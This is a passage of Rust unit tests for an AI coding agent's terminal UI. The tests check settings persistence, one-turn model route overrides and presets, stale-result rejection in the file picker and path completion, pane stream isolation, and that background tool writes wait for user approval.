        other => panic!("compact on should save explicitly, got {other:?}"),
    };
    assert!(enabled);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveCompactMode(enabled),
        &sessions,
        &mut config,
        &store,
    );
    assert!(store.load().unwrap().ui.compact_mode);

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "before send");
    assert_eq!(visible_setting_labels(&state), ["Filter"]);
    assert_eq!(selected_setting_value(&state), "off");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let kept_off = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveFilterPreview(enabled)) => enabled,
        other => panic!("current filter choice should save explicitly, got {other:?}"),
    };
    assert!(!kept_off);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveFilterPreview(kept_off),
        &sessions,
        &mut config,
        &store,
    );
    assert!(!store.load().unwrap().ui.filter_preview);
    assert!(!state.task_filter_preview_enabled);

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "before send");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('k'));
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let filter_on = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveFilterPreview(enabled)) => enabled,
        other => panic!("filter on should save explicitly, got {other:?}"),
    };
    assert!(filter_on);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveFilterPreview(filter_on),
        &sessions,
        &mut config,
        &store,
    );
    assert!(store.load().unwrap().ui.filter_preview);
    assert!(state.task_filter_preview_enabled);
    assert!(config.ui.filter_preview);

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "status indicators");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('k'));
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let indicators = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveStatusIndicators(enabled)) => enabled,
        other => panic!("status indicators should save explicitly, got {other:?}"),
    };
    assert!(indicators);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveStatusIndicators(indicators),
        &sessions,
        &mut config,
        &store,
    );
    assert!(store.load().unwrap().ui.status_indicators);

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "status indicators");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let still_on = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveStatusIndicators(enabled)) => enabled,
        other => panic!("current status indicators should stay on, got {other:?}"),
    };
    assert!(still_on);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveStatusIndicators(still_on),
        &sessions,
        &mut config,
        &store,
    );
    assert!(store.load().unwrap().ui.status_indicators);

    for (query, label, id) in [
        (
            "status line",
            "Status line",
            tui::commands::CommandId::Statusline,
        ),
        ("keymap", "Keymap", tui::commands::CommandId::Keymap),
        (
            "permissions",
            "Permissions",
            tui::commands::CommandId::Permissions,
        ),
    ] {
        open_real_settings(&mut state, &config, &store);
        paste_settings(&mut state, query);
        select_visible_setting(&mut state, label);
        press_settings(&mut state, crossterm::event::KeyCode::Enter);
        match state.pending_input_action.take() {
            Some(tui::commands::InputAction::Command(action)) => assert_eq!(action.id, id),
            other => panic!("{query} should open its screen, got {other:?}"),
        }
    }

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "status");
    let labels = visible_setting_labels(&state);
    assert!(labels.iter().any(|label| label == "Status indicators"));
    assert!(labels.iter().any(|label| label == "Status line"));
    press_settings(&mut state, crossterm::event::KeyCode::Esc);
    press_settings(&mut state, crossterm::event::KeyCode::Esc);
    assert!(state.config_hub.is_none());

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "sandbox");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('j'));
    press_settings(&mut state, crossterm::event::KeyCode::Char('j'));
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    assert!(state.pending_input_action.is_none());
    assert_eq!(
        state
            .sandbox_hub
            .as_ref()
            .and_then(|hub| hub.confirmation)
            .map(|confirmation| confirmation.target),
        Some(crate::sandbox::SandboxMode::Off)
    );
    state.sandbox_hub = None;

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "current model");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    assert!(state.model_picker_open);
    state.model_picker_open = false;

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "notification");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('j'));
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    assert!(matches!(
        state.pending_input_action,
        Some(tui::commands::InputAction::SaveNotification(_))
    ));
    state.pending_input_action = None;

    for (query, label, id) in [
        (
            "provider",
            "Provider setup",
            tui::commands::CommandId::Provider,
        ),
        ("mcp", "MCP servers", tui::commands::CommandId::Mcp),
        ("skills", "Skills", tui::commands::CommandId::Skills),
        ("hooks", "Hooks", tui::commands::CommandId::Hooks),
    ] {
        open_real_settings(&mut state, &config, &store);
        paste_settings(&mut state, query);
        select_visible_setting(&mut state, label);
        press_settings(&mut state, crossterm::event::KeyCode::Enter);
        match state.pending_input_action.take() {
            Some(tui::commands::InputAction::Command(action)) => assert_eq!(action.id, id),
            other => panic!("{query} should keep its command, got {other:?}"),
        }
    }

    let mut bare = state;
    bare.run_capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare);
    bare.pending_input_action = None;
    open_real_settings(&mut bare, &config, &store);
    paste_settings(&mut bare, "palette");
    press_settings(&mut bare, crossterm::event::KeyCode::Enter);
    press_settings(&mut bare, crossterm::event::KeyCode::Char('j'));
    press_settings(&mut bare, crossterm::event::KeyCode::Enter);
    assert!(bare.pending_input_action.is_none());
    assert_eq!(store.load().unwrap().ui.theme, chosen);
    for name in [
        "theme",
        "compact-mode",
        "status-indicators",
        "statusline",
        "keymap",
        "permissions",
    ] {
        assert!(
            tui::commands::matching_commands(name, false)
                .iter()
                .any(|command| command.name == name || command.aliases.contains(&name)),
            "{name} should remain a slash command"
        );
    }
}

#[test]
fn settings_sheet_saves_added_preferences_and_opens_existing_screens() {
    let (temp, store, mut config, mut state) = settings_fixture();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    config.model_profiles.insert(
        "test/model".into(),
        toml::from_str(r#"reasoning_efforts = ["low", "high"]"#).unwrap(),
    );
    state.current_model = Some(crate::app::ModelInfo {
        id: "model".into(),
        provider: "test".into(),
        display_name: "Model".into(),
    });
    state.reasoning_effort = Some(config::ReasoningEffort::Low);

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "timestamps");
    assert_eq!(visible_setting_labels(&state), ["Transcript timestamps"]);
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('k'));
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let timestamps = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveSetting(crate::app::SettingWrite::Toggle {
            toggle: crate::app::SettingsToggle::TranscriptTimestamps,
            enabled,
        })) => enabled,
        other => panic!("timestamps should save, got {other:?}"),
    };
    assert!(timestamps);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveSetting(crate::app::SettingWrite::Toggle {
            toggle: crate::app::SettingsToggle::TranscriptTimestamps,
            enabled: timestamps,
        }),
        &sessions,
        &mut config,
        &store,
    );
    assert!(state.show_transcript_timestamps);
    assert!(store.load().unwrap().ui.transcript.timestamps);

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "task breakdown");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('j'));
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let breakdown = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveSetting(crate::app::SettingWrite::Toggle {
            toggle: crate::app::SettingsToggle::TaskBreakdown,
            enabled,
        })) => enabled,
        other => panic!("task breakdown should save, got {other:?}"),
    };
    assert!(!breakdown);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveSetting(crate::app::SettingWrite::Toggle {
            toggle: crate::app::SettingsToggle::TaskBreakdown,
            enabled: breakdown,
        }),
        &sessions,
        &mut config,
        &store,
    );
    assert!(!state.automatic_task_breakdown);
    assert!(!store.load().unwrap().agent.automatic_task_breakdown);
    config.model_profiles.insert(
        "test/model".into(),
        toml::from_str(r#"reasoning_efforts = ["low", "high"]"#).unwrap(),
    );

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "reasoning effort");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let choices = match &state.config_hub.as_ref().unwrap().page {
        crate::app::ConfigHubPage::Choices(page) => page
            .choices
            .iter()
            .map(|choice| choice.label.clone())
            .collect::<Vec<_>>(),
        other => panic!("reasoning should list efforts, got {other:?}"),
    };
    assert_eq!(choices, ["low", "high"]);
    press_settings(&mut state, crossterm::event::KeyCode::Esc);

    for (query, label, id) in [
        (
            "filter rules",
            "Filter rules",
            tui::commands::CommandId::Filter,
        ),
        (
            "prompt cache",
            "Prompt cache",
            tui::commands::CommandId::PromptCache,
        ),
    ] {
        open_real_settings(&mut state, &config, &store);
        paste_settings(&mut state, query);
        select_visible_setting(&mut state, label);
        press_settings(&mut state, crossterm::event::KeyCode::Enter);
        match state.pending_input_action.take() {
            Some(tui::commands::InputAction::Command(action)) => assert_eq!(action.id, id),
            other => panic!("{label} should open its screen, got {other:?}"),
        }
    }

    let mut bare = state;
    bare.run_capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare);
    bare.pending_input_action = None;
    open_real_settings(&mut bare, &config, &store);
    paste_settings(&mut bare, "timestamps");
    press_settings(&mut bare, crossterm::event::KeyCode::Enter);
    press_settings(&mut bare, crossterm::event::KeyCode::Char('k'));
    press_settings(&mut bare, crossterm::event::KeyCode::Enter);
    assert!(bare.pending_input_action.is_none());
    assert!(store.load().unwrap().ui.transcript.timestamps);
    let _ = temp;
}

#[test]
fn settings_sheet_catalog_renders_theme_and_saved_rows() {
    let (_temp, store, config, mut state) = settings_fixture();
    open_real_settings(&mut state, &config, &store);
    let rendered = tui::test_support::render_to_text(&state, 120, 90);
    assert!(rendered.contains("Theme"));
    assert!(rendered.contains("Setting descriptions"));
    assert!(rendered.lines().any(|line| {
        line.contains("Color theme for the terminal UI") && line.contains("Theme")
    }));
    assert!(rendered.contains(config.ui.theme.label()));
    assert!(rendered.contains("Compact mode"));
    assert!(rendered.contains("Status indicators"));
    assert!(rendered.contains("Status line"));
    assert!(rendered.contains("Keymap"));
    assert!(rendered.contains("Permissions"));
    assert!(rendered.contains("Filter"));
    assert!(rendered.contains("Transcript timestamps"));
    assert!(rendered.contains("Filter rules"));
    assert!(rendered.contains("Personality"));
    assert!(rendered.contains("off"));
}

#[test]
fn settings_sheet_saves_whether_row_notes_are_shown() {
    let (temp, store, mut config, mut state) = settings_fixture();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    assert!(config.ui.setting_descriptions);
    assert!(state.show_setting_descriptions);
    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "setting descriptions");
    assert_eq!(visible_setting_labels(&state), ["Setting descriptions"]);
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('j'));
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let enabled = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveSetting(crate::app::SettingWrite::Toggle {
            toggle: crate::app::SettingsToggle::SettingDescriptions,
            enabled,
        })) => enabled,
        other => panic!("setting descriptions should save, got {other:?}"),
    };
    assert!(!enabled);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveSetting(crate::app::SettingWrite::Toggle {
            toggle: crate::app::SettingsToggle::SettingDescriptions,
            enabled,
        }),
        &sessions,
        &mut config,
        &store,
    );
    assert!(!state.show_setting_descriptions);
    assert!(!store.load().unwrap().ui.setting_descriptions);
    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "theme");
    let rendered = tui::test_support::render_to_text(&state, 120, 40);
    assert!(rendered.contains("Theme"));
    assert!(
        !rendered.contains("Color theme for the terminal UI"),
        "{rendered}"
    );
    let _ = temp;
}

#[test]
fn ui_save_results_update_only_the_active_process_state() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    let store = ConfigStore::new(&path);
    let mut config = store.load_with_env(|_| None).unwrap();
    let mut state = AppState {
        theme_manager: Some(crate::app::ThemeManagerState {
            saved_theme: ui_settings::ThemeChoice::Builtin(ui_settings::UiTheme::Default),
            selected_idx: 2,
            filter: String::new(),
            busy: true,
            notice: None,
            error: None,
        }),
        ..AppState::default()
    };
    let result = perform_ui_save(
        &store,
        UiSaveRequest::Theme(ui_settings::ThemeChoice::Builtin(
            ui_settings::UiTheme::Amber,
        )),
    );
    apply_ui_save_result(&mut state, &mut config, result);
    assert_eq!(state.ui_theme, ui_settings::UiTheme::Amber);
    assert!(state.theme_manager.is_none());
    assert_eq!(store.load().unwrap().ui.theme, ui_settings::UiTheme::Amber);

    state.notification_picker = Some(crate::app::NotificationPickerState {
        saved: ui_settings::NotificationStyle::Off,
        selected_idx: 1,
        busy: true,
        error: None,
    });
    let result = perform_ui_save(
        &store,
        UiSaveRequest::Notification(ui_settings::NotificationStyle::Bel),
    );
    apply_ui_save_result(&mut state, &mut config, result);
    assert_eq!(
        state.notification_style,
        ui_settings::NotificationStyle::Bel
    );
    assert!(state.notification_picker.is_none());
    assert_eq!(
        store.load().unwrap().ui.notification,
        ui_settings::NotificationStyle::Bel
    );

    state.statusline_manager = Some(crate::app::StatuslineManagerState {
        selected_idx: 0,
        fields: vec![ui_settings::StatusField::Model],
        custom_configured: false,
        custom_enabled: false,
        refresh_secs: 5,
        busy: true,
        testing: false,
        notice: None,
        error: None,
    });
    let update = ui_settings::StatuslineUpdate {
        fields: vec![
            ui_settings::StatusField::Model,
            ui_settings::StatusField::Messages,
        ],
        custom_enabled: false,
    };
    let result = perform_ui_save(&store, UiSaveRequest::Statusline(update));
    apply_ui_save_result(&mut state, &mut config, result);
    assert_eq!(
        state.statusline_fields,
        vec![
            ui_settings::StatusField::Model,
            ui_settings::StatusField::Messages,
        ]
    );
    assert!(state.statusline_manager.is_none());
}

#[test]
fn status_command_results_are_generation_guarded_and_secret_free() {
    let mut state = AppState::default();
    state.status_command.generation = 7;
    state.status_command.running = true;
    assert!(!apply_status_command_result(
        &mut state,
        6,
        Ok(ui_settings::StatusCommandOutput {
            text: "stale".into(),
            truncated: false,
        }),
    ));
    assert!(state.status_command.output.is_none());
    assert!(state.status_command.running);

    assert!(apply_status_command_result(
        &mut state,
        7,
        Err(ui_settings::StatusCommandError::TimedOut),
    ));
    assert_eq!(
        state.status_command.error.as_deref(),
        Some("custom status command timed out")
    );
    assert!(!state.status_command.running);
}

#[test]
fn one_turn_override_retains_original_baseline_and_restores_every_outcome() {
    let baseline = ModelInfo {
        provider: "primary".into(),
        id: "base".into(),
        display_name: "base".into(),
    };
    let first = ModelInfo {
        provider: "alternate".into(),
        id: "first".into(),
        display_name: "first".into(),
    };
    let replacement = ModelInfo {
        provider: "alternate".into(),
        id: "replacement".into(),
        display_name: "replacement".into(),
    };
    for outcome in [
        activity::TurnOutcome::Completed,
        activity::TurnOutcome::Failed,
        activity::TurnOutcome::Cancelled,
    ] {
        let mut state = AppState {
            current_model: Some(baseline.clone()),
            reasoning_effort: Some(config::ReasoningEffort::Medium),
            ..AppState::default()
        };
        set_one_turn_route(
            &mut state,
            first.clone(),
            Some(config::ReasoningEffort::High),
        );
        set_one_turn_route(&mut state, replacement.clone(), None);
        assert_eq!(state.current_model.as_ref(), Some(&replacement));

        consume_one_turn_route(&mut state);
        restore_one_turn_route_after(&mut state, outcome);
        assert_eq!(state.current_model.as_ref(), Some(&baseline));
        assert_eq!(
            state.reasoning_effort,
            Some(config::ReasoningEffort::Medium)
        );
        assert!(state.one_turn_route.is_none());
    }
}

#[test]
fn cancelling_an_unused_one_turn_override_restores_immediately() {
    let baseline = ModelInfo {
        provider: "primary".into(),
        id: "base".into(),
        display_name: "base".into(),
    };
    let mut state = AppState {
        current_model: Some(baseline.clone()),
        reasoning_effort: Some(config::ReasoningEffort::Low),
        ..AppState::default()
    };
    set_one_turn_route(
        &mut state,
        ModelInfo {
            provider: "alternate".into(),
            id: "once".into(),
            display_name: "once".into(),
        },
        Some(config::ReasoningEffort::High),
    );

    assert!(cancel_one_turn_route(&mut state));
    assert_eq!(state.current_model.as_ref(), Some(&baseline));
    assert_eq!(state.reasoning_effort, Some(config::ReasoningEffort::Low));
    assert!(!cancel_one_turn_route(&mut state));
}

#[test]
fn model_once_and_preset_commands_keep_routes_process_scoped_and_cancel_first() {
    let temp = tempfile::tempdir().unwrap();
    let store = ConfigStore::new(temp.path().join("config.toml"));
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([
        (
            "primary".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: "http://127.0.0.1:1/v1".into(),
                api_key: String::new(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["base".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
        (
            "alternate".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: "http://127.0.0.1:1/v1".into(),
                api_key: String::new(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["first".into(), "replacement".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
    ]);
    config.route_presets.insert(
        "daily".into(),
        config::RoutePreset {
            provider: "alternate".into(),
            model: "replacement".into(),
            reasoning_effort: None,
        },
    );
    let baseline = ModelInfo {
        provider: "primary".into(),
        id: "base".into(),
        display_name: "base".into(),
    };
    let mut state = AppState {
        current_model: Some(baseline.clone()),
        model_list: vec![
            baseline.clone(),
            ModelInfo {
                provider: "alternate".into(),
                id: "first".into(),
                display_name: "first".into(),
            },
            ModelInfo {
                provider: "alternate".into(),
                id: "replacement".into(),
                display_name: "replacement".into(),
            },
        ],
        ..AppState::default()
    };

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Model,
            args: "first --once".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert_eq!(state.current_model.as_ref().unwrap().id, "first");
    assert_eq!(
        state
            .one_turn_route
            .as_ref()
            .unwrap()
            .baseline
            .model
            .as_ref(),
        Some(&baseline)
    );
    assert_eq!(config.defaults.provider, "deepseek");

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Model,
            args: "replacement --once".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert_eq!(state.current_model.as_ref().unwrap().id, "replacement");
    assert_eq!(
        state
            .one_turn_route
            .as_ref()
            .unwrap()
            .baseline
            .model
            .as_ref(),
        Some(&baseline)
    );

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Preset,
            args: "daily".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(state.one_turn_route.is_none());
    assert_eq!(state.current_model.as_ref().unwrap().id, "replacement");

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::PresetSave,
            args: "daily".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(!state.route_preset_overwrite.as_ref().unwrap().save_selected);
}

#[test]
fn ordinary_model_commands_restore_unused_override_even_when_selection_is_unknown() {
    let temp = tempfile::tempdir().unwrap();
    let store = ConfigStore::new(temp.path().join("config.toml"));
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let config = CaConfig::default_config();
    let baseline = ModelInfo {
        provider: "primary".into(),
        id: "base".into(),
        display_name: "base".into(),
    };
    let mut state = AppState {
        current_model: Some(baseline.clone()),
        model_list: vec![baseline.clone()],
        reasoning_effort: Some(config::ReasoningEffort::Low),
        ..AppState::default()
    };
    set_one_turn_route(
        &mut state,
        ModelInfo {
            provider: "alternate".into(),
            id: "once".into(),
            display_name: "once".into(),
        },
        Some(config::ReasoningEffort::High),
    );

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Model,
            args: "missing".into(),
        },
        &sessions,
        &config,
        &store,
    );

    assert!(state.one_turn_route.is_none());
    assert_eq!(state.current_model.as_ref(), Some(&baseline));
    assert_eq!(state.reasoning_effort, Some(config::ReasoningEffort::Low));
    assert_eq!(
        state.status_message.as_deref(),
        Some("Unknown model: missing")
    );
}

#[test]
fn preset_save_validates_names_refuses_bare_and_keeps_route_on_save_failure() {
    let temp = tempfile::tempdir().unwrap();
    let store = ConfigStore::new(temp.path().join("config.toml"));
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let config = CaConfig::default_config();
    let route = ModelInfo {
        provider: "deepseek".into(),
        id: "deepseek-v4-flash".into(),
        display_name: "DeepSeek".into(),
    };
    let mut state = AppState {
        current_model: Some(route.clone()),
        reasoning_effort: Some(config::ReasoningEffort::Medium),
        ..AppState::default()
    };

    for invalid in ["", "Upper", "has space"] {
        execute_command_action(
            &mut state,
            tui::commands::CommandAction {
                id: tui::commands::CommandId::PresetSave,
                args: invalid.into(),
            },
            &sessions,
            &config,
            &store,
        );
        assert!(state.pending_input_action.is_none());
    }

    state.run_capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare);
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::PresetSave,
            args: "daily".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("bare mode"));
    assert!(state.pending_input_action.is_none());

    state.run_capabilities =
        runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Default);
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::PresetSave,
            args: "daily".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(matches!(
        state.pending_input_action,
        Some(tui::commands::InputAction::SaveRoutePreset { ref name, .. }) if name == "daily"
    ));

    state.pending_input_action = None;
    state.status_message = Some("Saving route preset…".into());
    let before = (state.current_model.clone(), state.reasoning_effort);
    apply_ui_save_result(&mut state, &mut config.clone(), Err("disk full".into()));
    assert_eq!(
        (state.current_model.clone(), state.reasoning_effort),
        before
    );
    assert_eq!(
        state.status_message.as_deref(),
        Some("Could not save route preset: disk full")
    );
}

#[tokio::test]
async fn one_turn_override_prepares_the_selected_route_then_restores() {
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([
        (
            "primary".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: "http://127.0.0.1:1/v1".into(),
                api_key: "${CA_CFG124_PRIMARY_MISSING}".into(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["base".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
        (
            "alternate".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: "http://127.0.0.1:1/v1".into(),
                api_key: "${CA_CFG124_ALTERNATE_MISSING}".into(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["once".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
    ]);
    let baseline = ModelInfo {
        provider: "primary".into(),
        id: "base".into(),
        display_name: "base".into(),
    };
    let mut state = AppState {
        current_model: Some(baseline.clone()),
        ..AppState::default()
    };
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "use the one-turn route".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    set_one_turn_route(
        &mut state,
        ModelInfo {
            provider: "alternate".into(),
            id: "once".into(),
            display_name: "once".into(),
        },
        None,
    );
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;

    start_llm_turn(&mut state, &config, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let snapshot = state.request_store.snapshot().unwrap();
    assert_eq!(
        (snapshot.provider.as_str(), snapshot.model.as_str()),
        ("alternate", "once")
    );
    assert!(state.one_turn_route.as_ref().unwrap().consumed);

    state.turn_lifecycle.fail();
    state.outcome_tracker.record_failure();
    let completion = state.turn_lifecycle.take_completion().unwrap();
    assert!(restore_one_turn_route_after(&mut state, completion.outcome));
    assert_eq!(state.current_model.as_ref(), Some(&baseline));
}

#[test]
fn file_picker_snapshots_reject_stale_or_closed_generations() {
    let mut state = AppState {
        file_picker_open: true,
        file_picker_generation: 4,
        ..AppState::default()
    };
    let stale_index = attachments::FileIndexSnapshot {
        generation: 3,
        files: Arc::new(vec![attachments::IndexedFile {
            root_id: "root".into(),
            root_label: "workspace".into(),
            relative: "stale.rs".into(),
            reference: "stale.rs".into(),
            read_only: false,
        }]),
        discovered: 1,
        truncated: false,
        error: None,
    };
    assert!(!apply_file_picker_index_snapshot(&mut state, stale_index));
    assert!(state.file_picker_index.is_empty());

    let current_index = attachments::FileIndexSnapshot {
        generation: 4,
        files: Arc::new(Vec::new()),
        discovered: 0,
        truncated: false,
        error: None,
    };
    assert!(apply_file_picker_index_snapshot(&mut state, current_index));
    assert!(state.file_picker_index_ready);
    assert_eq!(state.file_picker_generation, 5);

    let stale_match = attachments::MatchSnapshot {
        generation: 4,
        entries: Vec::new(),
        total_matches: 99,
    };
    assert!(!apply_file_picker_match_snapshot(&mut state, stale_match));
    assert_eq!(state.file_picker_matches, 0);

    let current_match = attachments::MatchSnapshot {
        generation: 5,
        entries: Vec::new(),
        total_matches: 7,
    };
    assert!(apply_file_picker_match_snapshot(&mut state, current_match));
    assert_eq!(state.file_picker_matches, 7);
    state.file_picker_open = false;
    assert!(!apply_file_picker_match_snapshot(
        &mut state,
        attachments::MatchSnapshot {
            generation: 5,
            entries: Vec::new(),
            total_matches: 8,
        }
    ));
}

#[test]
fn path_completion_results_reject_stale_tokens_and_closed_surfaces() {
    let mut state = AppState::default();
    state.composer_ui.path_completion.open = true;
    state.composer_ui.path_completion.generation = 8;
    state.composer_ui.path_completion.token = "./src".into();
    let result = |generation, token: &str| tui::composer::PathCompletionResult {
        generation,
        token: token.into(),
        entries: vec![tui::composer::PathCompletionEntry {
            display: "src/".into(),
            replacement: "./src/".into(),
            is_dir: true,
        }],
        error: None,
    };

    assert!(!apply_path_completion_result(
        &mut state,
        result(7, "./src")
    ));
    assert!(!apply_path_completion_result(
        &mut state,
        result(8, "./spec")
    ));
    assert!(state.composer_ui.path_completion.entries.is_empty());
    assert!(apply_path_completion_result(&mut state, result(8, "./src")));
    state.composer_ui.path_completion.open = false;
    assert!(!apply_path_completion_result(
        &mut state,
        result(8, "./src")
    ));
}

#[tokio::test]
async fn pane_stream_channels_preserve_origin_identity() {
    let (router, mut receiver) = mpsc::unbounded_channel();
    let (first, first_forwarder) = pane_stream_channel(panes::PaneId::PRIMARY, router.clone());
    let second_id = panes::PaneId::from(2);
    let (second, second_forwarder) = pane_stream_channel(second_id, router);

    first.send(StreamMsg::AwaitingProvider(11)).unwrap();
    second.send(StreamMsg::AwaitingProvider(22)).unwrap();
    let mut routed = [
        receiver.recv().await.unwrap(),
        receiver.recv().await.unwrap(),
    ];
    routed.sort_by_key(|message| message.pane);
    assert_eq!(routed[0].pane, panes::PaneId::PRIMARY);
    assert!(matches!(routed[0].message, StreamMsg::AwaitingProvider(11)));
    assert_eq!(routed[1].pane, second_id);
    assert!(matches!(routed[1].message, StreamMsg::AwaitingProvider(22)));

    first_forwarder.abort();
    second_forwarder.abort();
}

#[test]
fn background_mutations_wait_for_focused_approval() {
    let mut state = AppState::default();
    let area = ratatui::layout::Rect::new(0, 0, 120, 32);
    let mut deck = state.pane_deck.take().unwrap();
    let second = deck
        .split(
            &state,
            panes::SplitAxis::Vertical,
            state.new_pane_from(),
            area,
        )
        .unwrap();
    state.pane_deck = Some(deck);
    panes::focus(&mut state, second).unwrap();
    panes::materialize(&mut state, panes::PaneId::PRIMARY).unwrap();
    state.turn_lifecycle.begin();
    state.manual_resolutions.begin(vec![
        crate::interaction::PendingManualResolution::Execution(
            crate::interaction::PendingExecution {
                tool_name: "write_file".into(),
                tool_args: serde_json::json!({"path":"owned.txt","content":"safe"}).to_string(),
                tool_id: "call-write".into(),
                network_allowed: false,
                pre_resolved: None,
            },
        ),
    ]);
    let (sender, mut receiver) = mpsc::unbounded_channel();
    let mut stream = None;

    activate_next_manual_resolution(&mut state, &CaConfig::default(), &sender, &mut stream);

    assert_eq!(
        state
            .approval_queue
            .current()
            .map(|approval| approval.tool_id.as_str()),
        Some("call-write")
    );
    assert!(receiver.try_recv().is_err());
    assert!(state
        .status_message
        .as_deref()
        .is_some_and(|message| message.contains("needs approval")));
}

#[test]
fn simultaneous_pane_streams_keep_text_and_generations_isolated() {
    fn streaming() -> StreamingState {
        StreamingState {
            provider_text: Default::default(),
            content: String::new(),
            tool_calls: Vec::new(),
            thinking: None,
            response_items: Vec::new(),
            last_usage: None,
            usage_handle: usage::UsageHandle::test_handle(),
            reasoning_started_at: None,
            reasoning_duration: None,
            generation_started_at: None,
        }
    }

    let mut state = AppState {
        stream_generation: 41,
        streaming: Some(streaming()),
